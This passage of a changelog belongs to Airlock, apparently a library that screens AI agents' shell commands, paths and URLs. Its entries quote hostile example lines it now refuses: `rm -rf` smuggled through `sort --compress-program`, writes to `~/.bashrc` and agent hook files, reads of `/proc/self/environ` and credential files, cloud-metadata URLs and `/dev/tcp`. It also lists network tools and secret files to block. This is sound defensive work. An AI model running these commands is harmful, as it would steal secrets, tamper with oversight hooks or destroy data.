- `SafePath` and the shell policy's `redirect_deny` refuse the hook, plugin and MCP files
  of every door host (Codex, Cursor, Copilot, Gemini CLI, Droid, Augment, Devin, Kiro, Amp,
  OpenCode, Kilo Code, Junie, Warp, Cline, goose, Zed), VS Code's workspace and user
  settings and Airlock's own policy and state directories. 1.3.3 held Claude Code's hook
  files but none of these, so `allow=("tee *",)` admitted `tee .codex/hooks.json`.
- `read_deny` holds the MCP files that carry a server's environment (`.codex/config.toml`,
  `.gemini/settings.json`, Junie's, Warp's, Cline's and goose's), as it has held `.mcp.json`
  since 0.21.0.
- The shell policy reads a removal as a write: the files `rm`, `unlink` and `shred` name, a
  source `mv` moves away, what `rsync --remove-source-files` sends and what `find -delete`
  removes meet `redirect_deny` (`rm .codex/hooks.json`, `mv .cursor/hooks.json /tmp/x`).
  find's `-fprint`, `-fprint0`, `-fprintf` and `-fls` files are read as writes.
- `SafePath`, `FilesystemPolicy` and the shell policy read a path in more of the spellings
  a file system opens as the same file.
- A shell line holding a character that no shell passes on as written is refused as
  `unanalyzable`.

### Changed

- `cp settings.json .vscode/` is denied (it writes `.vscode/settings.json`), and so is a
  command that may fill one of the listed directories (`mv dependabot.yml .github/`,
  `cp -r workflows .github/`), as `cp -r rules .cursor/` has been since 1.3.2. Naming the
  target (`mv dependabot.yml .github/dependabot.yml`) is allowed.
- Removing a directory that holds a listed file is denied (`rm -r .github`, `rm -rf .git`),
  and so are `rm .codex/*` and `rm -f .github/*.json`; under the allow-everything preset
  the paths xargs hands a remover or a find are asked about (`ls *.tmp | xargs rm`,
  `ls | xargs find`).
- `read_deny` refuses `cat .codex/config.toml`, `cat .gemini/settings.json`,
  `git add .codex/config.toml` and a recursive read of those directories. Hook and plugin
  files stay readable.
- `SafePath` and `FilesystemPolicy` refuse, and the shell policy asks about, a path that
  holds more spellings than the check reads, and a few file names that may be another
  spelling of a listed name are refused.
- The digest of every `SecurityPolicy` with a default shell policy moves, since the default
  `redirect_deny` and `read_deny` grew (as in 0.10.41).

### Documentation

- The shell-commands guide lists the door hosts' files, the removal reading and what it does
  not see; the API page lists the new `AGENT_CONFIG_DENY_PATTERNS` entries; the Gemini and
  Zed door pages say where each host keeps the files the lists hold.

## [1.3.4] - 2026-12-19

A patch release: shell rules read more of the values the shell gives a command, and more of
the files some programs write. The change only adds refusals: a differential against 1.3.3
(3.4 million decisions under ten policies) found no verdict lowered. Some ordinary lines are now
asked about or denied; Changed says which kinds.

### Fixed

- A glob a `for` or `select` loop or an assignment hands an interpreter's options
  (`for f in *.js; do node "$f"; done`, `X=*.js; node $X`) is held as `node *.js` has been
  since 1.3.3 (rule `option (undecided glob)`); `./*.js` still admits it.
- `ShellCommandPolicy` reads more of the values the shell gives an interpreter's options
  and its program, the names some builtins assign and the files some programs write, in
  more of the ways the shell and the programs read them.
- A line whose brackets, expansions or subscripts nest deeply is read in time that grows
  with its length; past a nesting budget it is refused as `unanalyzable`.

### Changed

- Stricter under an allow rule for the program or `default="allow"`: more lines whose
  meaning depends on values the shell decides only when it runs are denied as
  `unanalyzable`, a line that sets one more variable that changes what a command runs is
  denied, and some lines whose words a shell option the line sets may change, or that run
  a program writing files beside its inputs, are asked about. Where the policy's
  `default` is `"ask"` with no rule naming them, the lines now asked about were asked about
  before, and the lines now denied were asked about.

## [1.3.3] - 2026-12-19

A patch release: shell rules read where more programs write, and what the runner programs
start. The change only adds refusals: a differential against 1.3.2 found no verdict lowered.
Some ordinary lines are now asked about or denied; Changed lists them.

### Fixed

- `ShellCommandPolicy` checks the paths more programs write against `redirect_deny`, as it
  checks a redirection: `curl -o`, `-O`, `--output-dir` and an upload to a `file:` URL
  (its path read without the query and fragment curl drops),
  `wget -O`, `-P` and the file a plain `wget URL` saves, `sort -o`, `uniq`, `perl -i` and
  `ruby -i`, `patch`, `split`, `csplit`, `base64 -o`, `iconv -o`, `truncate`, `sponge`,
  `xxd`, openssl's `-out` and serial files, `ssh-keygen -f`, and the compressors (gzip,
  bzip2, xz, zstd, lz4, pigz, pbzip2, lbzip2, the lzip family, lzop), whose output is read
  under every suffix each takes off, in any case, and `cpio` and `pax` (the archive, a copy's
  directory, and an extraction that may write absolute paths, which is held). The 1.3.2
  guide listed these as not read.
- A link the line makes and then writes through (`ln -s .git/hooks h && cp x h/pre-commit`)
  is followed, also when `rsync` or `ditto` carries it or a copy of `.` or of a glob takes
  it along; a write into a copy `cpio -p`, `pax -rw` or an archive made after a link is
  held. ssh's control and forwarded sockets (`-S`, `-L`, `-D`) are write targets.
- An option list a writer or valgrind reads from its environment (`GZIP`, `PIGZ`, `LZOP`,
  `XZ_OPT`, `VALGRIND_OPTS` and the like), set on the line, holds the command; for unzip and
  the compressors a value the line shows is read as options instead
  (`GZIP='-S rc' gzip -k ~/.bash` is denied). A `.valgrindrc` the line writes, or a file in
  `~/.config/firejail` on a line that runs firejail without `--noprofile`, holds it too.
- An unquoted glob before `--` that may expand to a file named like an option is held for
  writers and for programs whose options run a command (`./*` or `--` admits it); a `--`
  that is an option's value (`sort -o -- *`) ends nothing.
- The command `unshare`, `nsenter`, `flock`, `systemd-run`, `bwrap`, `firejail`,
  `fakeroot`, `script` and the other runners start is walked, and the paths they write or
  bind are write targets; with no command, those that would start a shell are refused.
- zsh's `=sort` is read as `sort` for the checks 1.3.1 added (`sort --compress-program`,
  the stdin tools and the rest).
- `ShellCommandPolicy` reads interpreter options and names, `~` write targets, glob
  brackets, option variables and the variables a line sets in more of the ways the
  programs and the shell do.

### Changed

- Stricter under an allow rule for the program or `default="allow"`: `curl -OJ`, `wget -r`,
  `lzop -x`, `truncate -s0 *.log` and a `$` operand of `truncate`, `sponge` or `split`
  are held; `mv ~/.bashrc ~/.bashrc.bak`,
  `fakeroot -l`, `dbus-run-session --config-file`, a `firejail --profile` file outside
  `/etc/firejail`, `firejail --join`, a `bwrap --symlink` beside a writable bind, a
  `systemd-run -p` property outside the read list and an unknown runner option are denied;
  `cp * dist/`, `tar czf a.tgz *`, `gzip *.log`, `sed -n p *.txt`, `sort *.txt`, `vim *.py`,
  `unzip -- *`, `curl -s -- *`, `python3 *`, `cpio -i < a.cpio`, `pax -r -f a.pax`,
  `GZIP=-9 gzip f` and a line that writes a firejail profile and runs firejail are asked
  about. Each is asked about where the policy's `default` is `"ask"` with no rule naming
  it.

### Documentation

- The shell guide describes the new writers, links, option-named globs and runners, and
  what is still not read.

## [1.3.2] - 2026-12-18

A patch release: shell rules read where a writer such as `cp`, `tee` or `dd` writes, as they
read a redirection. The change only adds refusals: a differential against 1.3.1 found no
verdict lowered. Some ordinary lines are now asked about or denied; Changed lists them.

### Fixed

- `ShellCommandPolicy` checks where `cp`, `mv`, `install`, `ln`, `rsync`, `scp`, `tee`,
  `dd of=`, `sed -i`, `tar -C`, `unzip -d` and `7z -o` write against `redirect_deny`
  and `redirect_allow`, as it checks a redirection, reading each destination as a file,
  and as a directory when the command may fill it. 1.3.1 judged them by their rules only,
  so `allow=("cp *", "tee *")` admitted `cp evil.cfg sub/.git/config` and `tee ~/.bashrc`.
  Agentica's CVE-2026-154724 is the class. `install` into `/usr/local/bin` now needs
  `redirect_allow`, as a redirection there did.
- `redirect_deny` also holds a `.git` file, `.git/modules/*/config`,
  `.git/modules/*/hooks/*` and `.git/config.worktree`.
- The reviews of this change added more of the same: backups and other files an option
  names (`cp -S`, `install -B`, `rsync --suffix`, `--write-batch`), GNU, BSD and
  `POSIXLY_CORRECT` option readings, tar's archive and renamings, `link`, `ditto`,
  `coreutils cp` and zsh's `=cp`, brace words, a source's name inside its destination and
  find's name tests as `{}`, scp and rsync to a loopback host, ssh's `-E` and
  `UserKnownHostsFile`, `commondir`, a worktree's or submodule's `config.worktree`, and
  the system `gitconfig` of a Homebrew, MacPorts or conda git. The shell guide lists them
  all.

### Changed

- Stricter under an allow rule for the writer or `default="allow"` (with the preset's
  `default="ask"` and no such rule, these lines were asked about already): a writer's path
  given through a variable (`tee "$LOG"`, `mv "$tmp" "$out"`,
  `for f in *.txt; do cp "$f" backup/; done`) or a glob (`sed -i s/a/b/ *.py`), and a
  relative write after `cd "$D"`, are asked about when the policy can ask, else denied, as
  `> "$LOG"` already was. Filling `/` or `~` itself (`cp -r payload ~/`), `mv x /dev/null`
  and a glob copied into a guarded directory (`cp *.json .vscode/`) are denied.

### Documentation

- The shell guide describes the writers' destinations and the git metadata it guards.

## [1.3.1] - 2026-12-17

A patch release: shell rules that follow the program an option starts, and refuse prompt
strings and tool shell escapes they cannot read. The change only adds refusals: a
differential against 1.3.0 found no verdict lowered.

### Added

- `examples/hr_dismissal_escalation.py`: an HR agent's dismissal and warning tools run only
  after a person approves that exact call, once, through `SQLiteApprovalLedger`.
  `docs/compliance/eu-quality-jobs-act.md` quotes the European Commission's Quality Jobs Act
  proposal (15 December 2026, Article 4(1)), an EU proposal that is not yet law.

### Fixed

- `ShellCommandPolicy` follows the program an option starts for `sort
  --compress-program`, `split --filter`, `sdiff` and `diff3 --diff-program`, `cpio
  --rsh-command`, `dpkg --pre-invoke` / `--post-invoke`, apt's `-o` hooks
  (`Pre-Invoke`, `Post-Invoke`, `Pre-Install-Pkgs`), and an `strace` or `ltrace -o`
  that starts with a pipe, and the program `SYSTEMD_PAGER` and `SYSTEMD_EDITOR` name.
  1.3.0 judged only the outer command, so `allow=("sort *",)` admitted
  `sort --compress-program='rm -rf /tmp/x' f`. apt's `-c` is refused. Kiro CLI's
  CVE-2026-152905 is the class.
- A `PS0` to `PS4` value that holds a command substitution is refused, in front of a
  command, on its own or through `export`.
- The shell escapes of gdb, psql, mysql, sqlite3 (`.shell`, `.system`), an `rpm --eval`
  with `%(` and `make --eval` or a `SHELL=` argument are refused as commands the policy
  cannot read.
- The reviews of this change added more of the same: mysql `pager`, `source` and
  `--defaults-file`, psql `\o |` and `COPY ... PROGRAM`, sqlite3 `.load`, `.output |`,
  `edit()` and `load_extension()`, startup-file variables such as `PSQLRC` and `HOME=`
  in front of these tools, the tools when a pipe, `xargs` or `find -exec` hands them their
  commands, and make's program variables (`CC=`) read with their flags. The shell guide
  lists them all.

### Documentation

- The shell guide lists the new options and refusals.

## [1.3.0] - 2026-12-16

A minor release: an argument role for an ID a tool puts into a URL path, shell rules that meet
a command hidden in a variable the line sets, and an origin guard that reads the peer address.
The shell change only adds refusals: a differential against 1.2.1 found no verdict lowered.

### Added

- An argument role, `path_segment`, for an argument a tool puts into a URL path
  (`@argument_roles(attachment_id="path_segment")`, or `x-airlock-role: path_segment` in a
  door's or an adapter's schema). A value with `/`, `\`, `?`, `#` or a control character, a
  `.` or `..` segment, or one that turns into any of these once percent-decoded, NFKC-folded
  or read as IIS and overlong UTF-8 escapes, is refused as `path_segment_escape` (step 2.74),
  whatever the policy. mcp-atlassian's CVE-2026-152952 is the class: a `../` in
  `attachment_id` reached other Confluence REST paths. `airlock red-team` attacks ID-named
  arguments this way (SARIF rule `RT008`).
- `McpOriginHostGuard.check_headers(headers, peer=...)` and the preset's `check` take the
  peer address and refuse a `Host` that names this machine, in any spelling, from a peer
  that is not loopback (`deny_remote_peer`), the ORBIT CVE-2026-152634 case.

### Changed

- `ShellCommandPolicy` deny and ask rules meet a command word that is a variable the line
  surely sets (`X=rm; $X -rf /tmp/x`, `${X:-ls}`, after `then`, `command` or `!`), with the
  value bash uses: the latest assignment the line's own shell surely ran, with no reset
  between. Each such command is decided as a written one. 1.2.1 left it to `default`.
- Argument roles are read again on every call from the whole decorator chain: above
  `@Airlock`, above a decorator that copies attributes, above `MCPAirlock` or `secure_tool`,
  or set after decoration. A `path_segment` role stands against any other role another layer
  gives the same argument. A role naming no parameter warns.
- The Claude Agent SDK and LangGraph adapters read `x-airlock-role` in the tool's own
  schema, as a door does. A door schema with a `path_segment` role where no check reads it
  (a nested property, the schema's own `allOf`, an unused `$defs` entry) is refused.
- `FilesystemPolicy(bind_resolved_paths=True)` never rebinds a `path_segment` argument.

### Documentation

- Argument roles, the shell guide and a new "HTTP transports: Origin and Host" section of
  the MCP guide: what `path_segment` refuses, which `$NAME` command words the rules read, and
  why the origin guard is no login.

## [1.2.1] - 2026-12-16

A patch release: `ShellCommandPolicy`, the URL checks and `airlock run` read what a shell or a
client will run or connect to in more of the ways it does. Every change only adds refusals: a
differential against 1.2.0 found no verdict lowered.

### Changed

- `airlock run` refuses a server command its package checks cannot follow, once the checks
  they can run admit it (`package_check_error`); 1.2.0 read such a command as one argv. A
  server started from inline code (`python -c`, `node -e`), an empty command and an `env` or
  `sudo` prefix that sets only `PATH`, `PYTHONPATH`, `PYTHONUSERBASE` or `HOME` keep their
  reading. Another loader variable in that prefix (`LD_PRELOAD`, `NODE_OPTIONS`) and a
  program `xargs` or `find` names from its input (`xargs -a names.txt -I{} {} serve`) refuse
  the launch.
- `EndpointPolicy` and the CIMD guard refuse a resolver answer that is not a canonical
  address (`010.0.0.1`, `8.8.8.8 127.0.0.1`, an IPv4 address with a zone) whatever
  `deny_on_resolution_failure` says. Only a custom `resolver` returns one.
- `ShellCommandPolicy` reads a variable's value only where the shell surely has it: a
  `NAME=value` in front of a command, in a pipeline, a subshell, the background, after `&&`
  or `||`, in a compound body or later in the line no longer stands for the variable
  elsewhere, so `F=x true; cat "$F"` is asked about or denied. `read`, `mapfile`,
  `printf -v`, `unset`, a nameref, zsh's setters and `${NAME:=WORD}` reset a value; a sourced
  file, an `eval` or `trap` of an expanded value, and a builtin naming its variable with a
  `$` (`read "$G"`) reset every value.

### Fixed

- `SafeURL`, `EndpointPolicy`, `SSRFEgressGuard`, the shell host check, the CIMD guard and
  the network airgap's connect check read a numeric host with a leading-zero part as
  decimal, as macOS's resolver and Java's `InetAddress` do (`https://010.0.0.1/` is 10.0.0.1
  to them; 1.2.0 read it only as 8.0.0.1), and check the IPv4 address a NAT64
  (`64:ff9b::/96`, `64:ff9b:1::/48`) or SIIT (`::ffff:0:0/96`) address carries
  (`https://[64:ff9b::a9fe:a9fe]/`, `https://[::ffff:0:a9fe:a9fe]/`). Allowlists and the
  airgap's `allowed_private_ips` read neither, so no allowlist widens.
- `SafeURL` counts the shared address space (`100.64.0.0/10`) and multicast as internal, as
  the other address checks do, and the LAN guard counts an IPv4-mapped bind in the shared
  space.
- `SafeURLValidator.resolve_and_pin` applies the rebinding check's rules to the answer it
  pins: an empty answer, an answer that is not a list, `127.1` and `010.0.0.1` are refused.
- `airlock run`'s installed-command check records a line it cannot read as an unread owner,
  never as no owner, and the install reading behind the publish-window guard raises where a
  further reading fails or its budget runs out, instead of leaving that reading out.
- `ShellCommandPolicy` refuses `su`, `runuser`, `newgrp` and `sg` opening a shell on a line
  with a pipe or input redirection, a shell behind a program known to run its arguments on
  such a line (`pkexec`, `ssh`, `strace`, `caffeinate`, `arch` and others), `.` or `source`
  of stdin in any spelling, and a shell line `find -exec` or `xargs -I` fills in.
- `ShellCommandPolicy` deny and ask rules meet a program reached through `//`, `/./` or
  `..`, the text of `eval`, `trap`, `alias` and a `mapfile -C` callback, what the time
  program and `toybox` run, and the line run by `rbash`, `ksh93` and other shells it did not
  know, versioned names included.
- `ShellCommandPolicy` rule matching takes linear time: an ask rule `* --force` over 16,000
  words took 32 s, now 0.07 s.

### Documentation

- The shell guide, `airlock run`, the configuration guide and the `SafeURL` reference: what
  1.2.1 reads, and what is still not read, including one known over-refusal
  (`echo x | docker run -i img grep bash`).

## [1.2.0] - 2026-12-15

A minor release: one new verdict, `deny_known_malicious_dependency`, and one new setting,
`check_dependencies_for_malware`, on by default, plus fixes to how `SafeURL`, `EndpointPolicy`
and `ShellCommandPolicy` read what a client or a shell will use.

### Added

- The publish-window guard asks the malware lookup about each dependency an npm
  manifest pins to an exact version (dependencies, optionalDependencies and
  peerDependencies, one hop). A listed one refuses the install as
  `deny_known_malicious_dependency`, naming the dependency and the advisory.
  @ttsc/graph 0.39.8 pins @ttsc/graph-darwin-arm64 0.39.8, listed as malware on
  13 December (MAL-2026-21803). `check_dependencies_for_malware=False` turns it off.
- Runnable Microsoft Agent Framework and Claude Agent SDK examples
  (`examples/microsoft_agent_framework_integration.py`,
  `examples/claude_agent_sdk_integration.py`), contributed by @ashishdhillon (#694, #696).

### Changed

- An npm install the publish-window guard checks takes longer, since it now asks OSV about
  each exact pin of the resolved version (up to 64, in parallel): `npm install
  @ttsc/graph@0.39.8` took a median of 1.5 s against 0.9 s on 1.1.0, and `npm install
  esbuild@0.25.0`, whose manifest pins 26 platform binaries, 2.1 s against 1.0 s (three
  cold runs each, live registry and OSV, 2026-12-15).
- `SafeURL` and `EndpointPolicy` refuse a host they cannot read as `unreadable_host`: one
  holding a control character (`%00`), a lone surrogate or a code point this Python's
  Unicode data does not assign, or one that folds to nothing (`.`, `%2e`).

### Fixed

- `SafeURL` refuses a private or loopback address written in integer, short, octal or
  hex form (`https://2130706433/`, `https://127.1/`, `https://10.1/`), and matches its
  blocked names, `extra_blocked_hosts` and `localhost` with trailing dots dropped and
  after NFKC folding (`https://metadata.google.internal./`, `https://ｌｏｃａｌｈｏｓｔ/`).
  1.1.0 passed all of these. CVE-2026-151921 is the same class.
- `EndpointPolicy.blocked_patterns` and its metadata names match the NFKC-folded host,
  so `ｅｖｉｌ.example.com` and `evil。example。com` meet `evil.example.com`.
- Both, and the MCP bridge's metadata names, also read a host with every character IDNA
  maps to nothing dropped (RFC 3454 table B.1 and the default-ignorable code points),
  percent-decoded, through the WHATWG IPv4 parser (`0x` is 0.0.0.0 to Node's `fetch`),
  and in its IDN forms both ways (IDNA2003 and nontransitional, so `faß.de` meets an
  `xn--fa-hia.de` entry); both read `*.localhost` as localhost (RFC 6761), match a deny
  entry that is an address at every form of it, and see through a zone id on the IPv6
  metadata address. Allowlists still match the host as written.
- `ShellCommandPolicy` rules meet a command word written with `$'...'` or `$"..."` as
  bash reads it, and it follows the line inside `su -c` and `runuser -c`.
- The same reading takes zsh's text too, stops at a NUL and wraps octal escapes as both
  shells do, decodes a `NAME=value` word before its value is followed (`PAGER=$'...'`),
  covers such a word anywhere in a command and the install check's reading, and reads a
  command after a keyword or precommand word (`time`, `!`, `{`, `then`, `exec`,
  `command`). It is a further reading: the line is still judged as written and the
  stricter verdict stands. `su` and `runuser` are read with getopt's rules, with and
  without permutation, and the command they run is judged on its own.
- `ShellCommandPolicy` follows the line a shell runs when options come after `-c`
  (`sh -c -- LINE`, `sh -co posix LINE`), and a `$"F"` word no longer lifts the hold on
  `"$F"`; both were so before 1.2.0 too.
- The publish-window guard reads a dependency spec's package name in linear time, and a
  manifest holding a lone surrogate no longer makes its non-registry dependency refusal
  raise. An endpoint refusal whose URL holds a lone surrogate no longer raises out of the
  call.

### Documentation

- Publish-window guard: dependencies pinned to a listed version, and what it skips.
- SafeURL, endpoint policies and the shell guide: which spellings are read, and what
  still passes.

## [1.1.0] - 2026-12-13

A minor release: one new setting, `startup_hook_import_owners`, and one fix to the
release-age lookup. Nothing in the covered surface changes.

### Fixed

- The release-age lookup reads npm registry answers up to 128 MiB (32 MiB before).
  vite's packument is 39 MB, so the preset refused every vite version as an unknown
  publish time, including 8.3.7, a fixed release for CVE-2026-140097 (on CISA KEV since
  2026-12-11). An answer over the limit is refused with the limit in the reason
  (`registry document over 134217728 bytes`).

### Added

- The startup check reports a `shadowed_import` finding when a distribution other than
  the expected one owns the files of `anthropic`, `openai`, `mcp` or `agent_airlock`
  (MAL-2026-21797, anthropic-utils). `startup_hook_import_owners` accepts a fork or
  turns a module off. `warn` by default, like the hook check; under `deny` the guarded call
  is refused with `block_reason` `startup_hook`. It reads `RECORD` files, so a file no
  `RECORD` names passes (an editable install, a file copied in by hand, a file uv installed
  that the wheel's own `RECORD` left out), and it reads the four packages' own files, not
  their dependencies.

### Changed

- The unknown-age refusal of the publish-window guard, and its `dependency check
  unavailable` and `malware lookup unavailable` notes, say why the registry's answer could
  not be read: an exception's class name, or that the answer was over the size limit.
- The once-per-process startup walk takes longer now that it reads the four packages: a
  median of 106 ms against 6 ms in a virtual environment holding the newest anthropic,
  openai, mcp and fastmcp, and 383 ms against 106 ms in a conda environment of 1,062
  distributions (2026-12-13). `airlock serve` still runs it before it listens.
- An `AirlockConfig` whose `startup_hook_allowlist` is not a mapping (an empty list or
  string) raises `ValueError` when it is built while the check is on, instead of on every
  guarded call.

### Documentation

- Startup guide: SDK imports another package installed. Publish-window guard: large
  packuments, and the Vite advisory that OSV does not list.

## [1.0.0] - 2026-12-13

The first stable release. The semantic-versioning promise in `RELEASES.md` applies from this
release: a change that breaks the covered surface (the names marked stable on the public API
page, the `policy_v1` and `door/v1` schemas, the `airlock` command line and the audit
record's fields) ships only in a major release, after a minor release has deprecated it.
This release removes what earlier releases deprecated for 1.0.0.

### Removed

- The 26 internal names deprecated in 0.18.0 no longer resolve from the package root:
  `ContextExtractor`, `FRAMEWORK_DECORATORS`, `StreamingState`, `bind_ledger`,
  `capabilities_to_list`, `create_context_from_args`, `create_honeypot_response`,
  `create_honeypot_response_async`, `get_required_capabilities`,
  `is_async_generator_function`, `is_generator_function`, `is_path_within_roots`,
  `mode_from_strict_bool`, `reset_all`, `reset_audit_logger`, `reset_circuit_breakers`,
  `reset_context`, `reset_conversation_tracker`, `reset_cost_tracker`, `reset_ledger`,
  `reset_network_interceptors`, `reset_observability`, `reset_sandbox_pool`,
  `set_current_context`, `should_soft_block` and `should_use_honeypot`. The `AttributeError`
  names the import to use, and the public API page lists each under "Removed from the root".
- `AirlockConfig.strict_mode` (use `unknown_args`) and the six settings nothing ever applied:
  `max_output_tokens`, `audit_otel_enabled`, `audit_otel_endpoint`,
  `audit_include_args_hash`, `anomaly_config` with its `[airlock.anomaly]` table, and
  `require_done_receipt`. An `airlock.toml` or a policy file's `[airlock]` table that names
  one fails to load, with an error naming the key and what to use instead.
  `AIRLOCK_STRICT_MODE` still set makes building an `AirlockConfig` raise `ValueError`, and so
  importing `agent_airlock`: read as unset, `true` would turn refusing ghost arguments into
  stripping them. `AIRLOCK_MAX_OUTPUT_TOKENS`, which never changed anything, is ignored with a
  warning.
- `SecureAnthropicClient(auto_process_tools=)`; `AnthropicClaudeAgentSDKAdapter`'s
  `managed_audit` and `auto_memory_policy`; `audit_managed_agent_invocation`,
  `ManagedAgentsAuditConfig`, `ManagedAgentSession` and the `audit_config` key of
  `claude_managed_agents_safe_defaults()`.
- `OAuthStateEntropyGuard(entropy_skip_threshold=)` and the same setting on the
  `oauth_state_injection_guard` preset, deprecated in 0.10.28 (it never changed a decision);
  the preset's remaining argument, `max_state_bytes`, is keyword-only.
- `unknown_args.mode_from_strict_bool` and `emit_deprecation_warning_for_strict_mode`.

### Changed

- `RELEASES.md` states the 1.0 rules: semantic versioning for the covered surface, a stable
  name removed only in a major release after a minor release deprecated it, and a
  provisional one after the two-minor deprecation period.
- `SECURITY.md`: the current line is `1.0.x`; the previous minor line gets critical and
  high-severity security fixes until 2027-03-13.
- The PyPI classifier is `Development Status :: 5 - Production/Stable`.
- `airlock verify` no longer counts `strict_mode=True` as protection; its JSON key
  `strict_mode_tools` keeps its name.

### Fixed

- An `audit_retention_days` of NaN or infinity in `airlock.toml` is refused; NaN passed the
  positive-number check.
- `SECURITY.md` and `vex/` list GHSA-rqr7-c9mm-mjmq, the `CodeSandboxBridgeGuard`
  string-code spellings fixed in 0.21.2.

## [0.21.2] - 2026-12-13

A patch release for `CodeSandboxBridgeGuard`: code a program holds in a string and runs is
read as the language reads the string.

### Fixed

- Code held in a string literal and run (`eval(...)`, `exec(...)`, `new Function(...)`) is
  also read with the literal's body decoded as the language decodes it, up to three strings
  deep: control escapes as white space and line ends (`eval("require(\t'fs')")`,
  `exec("from\tjs import eval")`), JavaScript's escape of punctuation as the character
  (`eval("require\('fs')")`), Python's triple-quoted strings across lines and a backslash
  before CRLF included. Literal pieces inside it are joined among themselves
  (`eval('require(\'f\' + \'s\')')`, pieces of two quote kinds included) and with the
  string's own pieces (`eval("require(\t" + "'fs')")`, an f-string's or a template's literal
  field), and the decoded text is NFKC-folded as Python folds an identifier
  (`exec("__ｉmport__('js')")`). These are readings added beside the old ones, so they
  only add refusals. A Python raw literal (`r''`) decodes nothing and is not read this way.
- Source whose first or second line names a coding other than UTF-8 (PEP 263), as a value or
  as the bytes a literal holds, is also read decoded with that coding, as Python decodes
  source bytes (`exec(b"# coding: utf-7\n...")`).
- A `\u{...}` escape with leading zeros is decoded, and a template field's literal may hold
  the other kinds of quote (`${"'fs'"}`).
- A value whose string literals hold more than eight times its own length in code is refused
  as unreadable (`deny_uninspectable`), so a value nested strings deep in every quote style
  cannot keep the guard reading for minutes. Real code is far below that (about five times at
  most in 18,564 files read on 2026-12-13); numpy's 148 KB `crackfortran.py`, read whole, is
  refused.
- `SECURITY.md` and `vex/` list GHSA-8r5h-h286-w7hq, the `CodeSandboxBridgeGuard` import
  spellings fixed in 0.21.1.

## [0.21.1] - 2026-12-13

A patch release for `CodeSandboxBridgeGuard`: three spellings of a Node host-module import
it now reads.

### Fixed

- A dynamic `import()` argument is read the way `require()`'s is: inside any mix of
  parentheses and brackets, in any of JavaScript's three quote styles, so `import(('fs'))`
  and `import(['node:fs'])` are refused like `import('fs')`. JavaScript reads a
  parenthesised string as the string and turns a one-element array into its string, so each
  names the module. Real dynamic imports whose argument is an expression
  (`import((0, url.pathToFileURL)(p).href)`) and modules outside the host list still pass.
- Code a program holds in a string and runs is also read with its escaped quotes and
  backslashes decoded, one level a round for up to three, as its `\u` and `\x` escapes
  already were, so the module named in `eval('require(\'fs\')')` or
  `new Function('return import(\'net\')')` is read, a quote spelled as an escape (`\x27`)
  included. This is a reading added beside the old ones, so it only adds refusals;
  `print('it\'s')` and Windows paths still pass.
- U+FEFF, which JavaScript reads as white space and Python's `\s` does not, is read as a
  space in an added reading, one an escape spells included, so `require(\ufeff'fs')` is
  refused like `require('fs')`.
- A `\N{...}` escape naming a lone surrogate no longer raises out of `evaluate()`; the
  escape is read as written.
- The module docstring lists an operator in a loader's argument (`import((0, 'fs'))`,
  `import([...['fs']])`) with the names a program computes, which this screen does not
  follow, and a test pins that boundary.

## [0.21.0] - 2026-12-12

A minor release, because it changes what two defaults refuse:

- `ShellCommandPolicy` reads what a command reads and the hosts it names: a credential, key or
  env file, secret-bearing agent configuration or `/proc/*/environ`, and a URL to a
  cloud-metadata, private or loopback address, are refused (the PortSwigger payload's three
  calls among them)
- `SafePath` refuses the new credential file list

It also recognises coverage.py's start-up hook as benign, logs once when the bundled malware
snapshot is over 30 days old, reads `tree -o` as a write, and adds the CVE-2026-85787
fixture. Each change below names its opt-out.

### Changed

- `ShellCommandPolicy` reads what a command reads (`read_deny`, `read_allow`): every word of
  every command the line runs, every `<` redirection, every value the line assigns
  (`RIPGREP_CONFIG_PATH=FILE`, `PAGER=FILE`), the words of shell text it does not follow
  (`eval`, `script -c`, `docker run img sh -c LINE`, `time sh -c LINE`), and the list
  options of `file -f`, `du --files0-from` and `find -files0-from`, are read as paths, and a
  credential, env or key file, agent configuration that carries secrets
  (`~/.claude/settings.json`, `~/.claude.json` and its backups, `.mcp.json`),
  `/proc/*/environ` or a process's own `/proc` directory, or `~`, `/`, `/home` or `/Users`,
  or a directory that holds one (`rg model ~/.claude`), is denied whatever the allow rules
  or `default` say, before any approver is asked. Paths are read through the values the
  line gives its variables (`X=~/.aws; cat $X/credentials`, `${Q:-.env}`), `$'...'`
  quoting, globs and brace expansions (a glob ending in `*` meets a suffix-only entry such
  as `*.env` when its own text makes part of the suffix: `cat config.*`), other spellings
  of a path on the machine (`/private/etc`, `/proc/self/root/..`, `/System/Volumes/Data`,
  WSL's `/mnt/c`), names compared after Unicode case folding (APFS reads `.ſsh` as
  `.ssh`), and a relative path that climbs above the line's directory read from `/` and a
  home as well (`cat ../../../../proc/self/environ`). What the line decides only when it
  runs is asked about when the policy can ask, else denied: a `$` value it does not give
  in a file reader's words (`cat "$F"`), a computed form of a value it gives, an array,
  `printf -v`, a nameref, more than 32 forms of a word, `popd`, `~1`, `$OLDPWD`, `/.vol`,
  a relative path of only `..` or a climb to a bare name two levels up, a file reader that
  `xargs` or `parallel` hands paths the line does not spell out (`ls | xargs cat`), an
  `xargs -I` or `find -exec` replace string inside a longer word, and every glob in a line
  that sets `GLOBIGNORE` or names `dotglob`, `globstar`, `extglob` or `GLOB_DOTS`. A grep
  pattern shaped like a path (`rg ~/.aws/credentials`) is read as one. Under
  `shell_command_defaults()`, `cat ~/.claude/settings.json`, `rg model
  ~/.claude/settings.json` and `cat /proc/self/environ` were allowed and are now refused.
  Opt out with `ShellCommandPolicy(read_deny=())`, or admit paths with `read_allow`.
- `ShellCommandPolicy` reads the hosts a command names (`internal_urls`,
  `allow_internal_hosts`): a `scheme://` URL (or a web URL with one slash, `http:/host`) in
  any word, its brace expansions, `$'...'` decoding and line values included, and a bare
  host for curl, curlie, wget, wget2, httpie, xh, aria2c, nc, ncat, netcat, telnet, socat,
  zsh's ztcp, gnutls-cli, websocat, wscat, grpcurl, lynx, w3m, links, elinks, ftp, lftp,
  tftp, `openssl s_client`, and a program the shell names only when it runs (`$C`), with a
  cloud-metadata, loopback, link-local, private, carrier-grade NAT, multicast or reserved
  address (by `SSRFEgressGuard`'s predicate, in every encoding it decodes) is denied, and
  so is a bash `/dev/tcp/HOST/PORT` redirection to one; a URL with no host, two `@` or a
  `\` in its authority is denied as unreadable; a URL the line builds or reads from a file
  (curl's `--expand-*`, `-K`, `--url @FILE`, wget's `-i`, `--config` and `-e input=`,
  `CURL_HOME=` / `WGETRC=` / `HOME=` beside a client, a client word the shell writes part
  of) and a `/dev/tcp` redirection to any other host are asked about when the policy can
  ask, else denied. Clients are matched by file name or the name before a `.` suffix
  (`nc.openbsd`, `curl.exe`). `curl http://169.254.169.254/...` under the preset was asked
